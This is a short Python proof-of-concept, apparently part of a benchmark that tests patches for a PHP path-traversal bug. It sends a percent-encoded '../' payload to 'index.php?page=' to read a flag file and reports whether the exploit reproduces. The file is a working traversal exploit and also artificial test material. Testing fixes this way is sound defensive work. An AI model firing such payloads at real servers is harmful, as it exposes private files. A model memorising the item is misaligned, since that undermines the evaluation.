"""Variant (class: path traversal / local file include, CWE-22) - URL-encoded traversal.

Same sink and entry point as the PoC, with the ``../`` separators percent-encoded (``..%2f``). The
PHP server URL-decodes the query value before ``$_GET['page']``, so on the unfiltered upstream the
decoded ``../../../../..`` climbs out of the web root to the flag (this variant reproduces on the
vulnerable build). The authored bad fix strips a leading ``../`` run from the already-decoded value,
so this leading-``../`` payload is blocked by it - a genuine, upstream-reproducing second technique
that the correct allowlist fix also stops. (variant_1, which does not start with ``../``, is the
payload that survives the bad fix at F6.)

Contract: as ``poc_target.py``.
"""
import os
import sys
import urllib.error
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")

# Pre-encoded: the server decodes %2f -> "/", giving ../../../../../root/flag.txt at the sink.
# Not passed through urllib.parse.quote (that would double-encode the % signs).
PAYLOAD = "..%2f..%2f..%2f..%2f..%2froot/flag.txt"

url = base + "/index.php?page=" + PAYLOAD
try:
    body = urllib.request.urlopen(url, timeout=25).read().decode("utf-8", "replace")  # noqa: S310
except urllib.error.HTTPError as exc:
    body = exc.read().decode("utf-8", "replace")
except Exception:  # noqa: BLE001
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
